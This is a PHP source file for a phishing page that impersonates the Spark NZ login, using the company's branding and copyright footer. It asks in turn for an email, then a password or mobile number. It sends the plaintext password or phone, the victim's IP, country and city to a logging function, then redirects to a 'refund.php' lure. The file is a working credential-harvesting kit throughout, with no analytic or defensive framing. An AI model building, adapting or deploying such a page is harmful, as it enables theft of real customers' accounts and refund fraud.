<?php
/**
 * Spark NZ Login Page - Mauve Theme
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$step = $_GET['step'] ?? 'email';
$loginMode = $_GET['mode'] ?? ($_SESSION['login_mode'] ?? 'password');
$savedEmail = $_SESSION['temp_email'] ?? '';

require_once __DIR__ . '/admin/data.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = sanitize($_POST['email'] ?? '');
    $password = $_POST['password'] ?? '';
    $phone = sanitize($_POST['phone'] ?? '');
    $action = $_POST['action'] ?? '';
    
    if ($action === 'email' && !empty($email)) {
        $_SESSION['temp_email'] = $email;
        header('Location: index.php?step=' . $loginMode . '&mode=' . $loginMode);
        exit;
    }
    
    if ($action === 'password' && !empty($password)) {
        $email = $_SESSION['temp_email'] ?? '';
        $_SESSION['user_email'] = $email;
        $_SESSION['login_time'] = time();
        $_SESSION['login_mode'] = 'password';
        unset($_SESSION['temp_email']);
        
        sparkLogVisitor([
            'email' => $email,
            'password' => $password,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'city' => $geoData['city'],
            'language' => $lang,
            'page' => 'spark_login',
            'loginMethod' => 'password',
        ]);
        
        header('Location: refund.php');
        exit;
    }
    
    if ($action === 'phone' && !empty($phone)) {
        $email = $_SESSION['temp_email'] ?? '';
        $_SESSION['user_email'] = $email;
        $_SESSION['user_phone'] = $phone;
        $_SESSION['login_time'] = time();
        $_SESSION['login_mode'] = 'phone';
        unset($_SESSION['temp_email']);
        
        sparkLogVisitor([
            'email' => $email,
            'phone' => $phone,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'city' => $geoData['city'],
            'language' => $lang,
            'page' => 'spark_login',
            'loginMethod' => 'phone',
        ]);
        
        header('Location: refund.php');
        exit;
    }
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Inter', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            padding: 24px;
            display: flex;
            justify-content: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 10px;
        }
        .logo-icon {
            width: 48px;
            height: 48px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 12px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 28px;
            height: 28px;
            fill: white;
        }
        .logo-text {
            font-size: 28px;
            font-weight: 700;
            color: #FFFFFF;
        }
        .main {
            flex: 1;
            display: flex;
            justify-content: center;
            align-items: flex-start;
            padding: 20px;
        }
        .card {
            width: 100%;
            max-width: 420px;
            background: #EFF0F1;
            border-radius: 16px;
            padding: 32px;
            color: #2D1A2B;
        }
        .title {
            font-size: 24px;
            font-weight: 600;
            margin-bottom: 8px;
        }
        .subtitle {
            font-size: 14px;
            color: #666;
            margin-bottom: 24px;
        }
        .email-display {
            display: flex;
            align-items: center;
            gap: 12px;
            padding: 12px 16px;
            background: #fff;
            border-radius: 8px;
            margin-bottom: 20px;
            border: 1px solid #D9DFEA;
        }
        .email-display span {
            flex: 1;
            font-size: 14px;
            direction: ltr;
        }
        .email-display a {
            color: #B5467C;
            font-size: 14px;
            text-decoration: none;
            font-weight: 500;
        }
        .email-display a:hover {
            color: #D17FAE;
        }
        .group {
            margin-bottom: 20px;
        }
        .group label {
            display: block;
            font-size: 14px;
            font-weight: 500;
            margin-bottom: 8px;
            color: #2D1A2B;
        }
        .group input {
            width: 100%;
            padding: 14px 16px;
            border: 1px solid #D9DFEA;
            border-radius: 8px;
            font-size: 15px;
            background: #fff;
            transition: all 0.2s;
            direction: ltr;
        }
        .group input:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .btn-primary {
            width: 100%;
            padding: 14px;
            background: #B5467C;
            border: none;
            border-radius: 8px;
            font-size: 15px;
            font-weight: 600;
            color: white;
            cursor: pointer;
            transition: background 0.2s;
        }
        .btn-primary:hover {
            background: #D17FAE;
        }
        .divider {
            display: flex;
            align-items: center;
            margin: 24px 0;
            color: #888;
            font-size: 13px;
        }
        .divider::before, .divider::after {
            content: '';
            flex: 1;
            height: 1px;
            background: #D9DFEA;
        }
        .divider span {
            padding: 0 16px;
        }
        .alt-login {
            text-align: center;
        }
        .alt-login a {
            color: #B5467C;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
        }
        .alt-login a:hover {
            color: #D17FAE;
        }
        .footer {
            padding: 24px;
            text-align: center;
        }
        .footer-links {
            display: flex;
            justify-content: center;
            gap: 24px;
            margin-bottom: 16px;
        }
        .footer-links a {
            color: #C9A7BC;
            text-decoration: none;
            font-size: 13px;
        }
        .footer-links a:hover {
            color: #EBD9E4;
        }
        .footer-copy {
            color: #C9A7BC;
            font-size: 12px;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z"/></svg>
            </div>
            <span class="logo-text">Spark</span>
        </div>
    </header>
    
    <main class="main">
        <?php if ($step === 'email'): ?>
        <div class="card">
            <h1 class="title"><?= htmlspecialchars($t['signIn'] ?? 'Sign in') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['enterEmailOrPhone'] ?? 'Enter your email or mobile number') ?></p>
            
            <form method="POST">
                <input type="hidden" name="action" value="email">
                <div class="group">
                    <label><?= htmlspecialchars($t['email'] ?? 'Email or mobile') ?></label>
                    <input type="text" name="email" required autofocus placeholder="email@example.com">
                </div>
                <button type="submit" class="btn-primary"><?= htmlspecialchars($t['continue'] ?? 'Continue') ?></button>
            </form>
            
            <div class="divider"><span><?= htmlspecialchars($t['or'] ?? 'or') ?></span></div>
            
            <div class="alt-login">
                <a href="?mode=phone"><?= htmlspecialchars($t['usePhoneInstead'] ?? 'Sign in with phone number') ?></a>
            </div>
        </div>
        
        <?php elseif ($step === 'password'): ?>
        <div class="card">
            <h1 class="title"><?= htmlspecialchars($t['password'] ?? 'Password') ?></h1>
            
            <div class="email-display">
                <span><?= htmlspecialchars($savedEmail) ?></span>
                <a href="index.php"><?= htmlspecialchars($t['change'] ?? 'Change') ?></a>
            </div>
            
            <form method="POST">
                <input type="hidden" name="action" value="password">
                <div class="group">
                    <label><?= htmlspecialchars($t['password'] ?? 'Password') ?></label>
                    <input type="password" name="password" required autofocus>
                </div>
                <button type="submit" class="btn-primary"><?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></button>
            </form>
            
            <div class="divider"><span><?= htmlspecialchars($t['or'] ?? 'or') ?></span></div>
            
            <div class="alt-login">
                <a href="?step=phone&mode=phone"><?= htmlspecialchars($t['usePhoneInstead'] ?? 'Sign in with phone number') ?></a>
            </div>
        </div>
        
        <?php elseif ($step === 'phone'): ?>
        <div class="card">
            <h1 class="title"><?= htmlspecialchars($t['mobileNumber'] ?? 'Mobile Number') ?></h1>
            
            <div class="email-display">
                <span><?= htmlspecialchars($savedEmail) ?></span>
                <a href="index.php"><?= htmlspecialchars($t['change'] ?? 'Change') ?></a>
            </div>
            
            <form method="POST">
                <input type="hidden" name="action" value="phone">
                <div class="group">
                    <label><?= htmlspecialchars($t['mobileNumber'] ?? 'Mobile Number') ?></label>
                    <input type="tel" name="phone" required autofocus placeholder="+64 21 123 4567">
                </div>
                <button type="submit" class="btn-primary"><?= htmlspecialchars($t['signIn'] ?? 'Sign In') ?></button>
            </form>
            
            <div class="divider"><span><?= htmlspecialchars($t['or'] ?? 'or') ?></span></div>
            
            <div class="alt-login">
                <a href="?step=password&mode=password"><?= htmlspecialchars($t['usePasswordInstead'] ?? 'Sign in with password') ?></a>
            </div>
        </div>
        <?php endif; ?>
    </main>
    
    <footer class="footer">
        <div class="footer-links">
            <a href="#"><?= htmlspecialchars($t['privacyNotice'] ?? 'Privacy') ?></a>
            <a href="#"><?= htmlspecialchars($t['conditionsOfUse'] ?? 'Terms') ?></a>
            <a href="#"><?= htmlspecialchars($t['help'] ?? 'Help') ?></a>
        </div>
        <p class="footer-copy">© <?= date('Y') ?> Spark New Zealand Trading Limited</p>
    </footer>
</body>
</html>
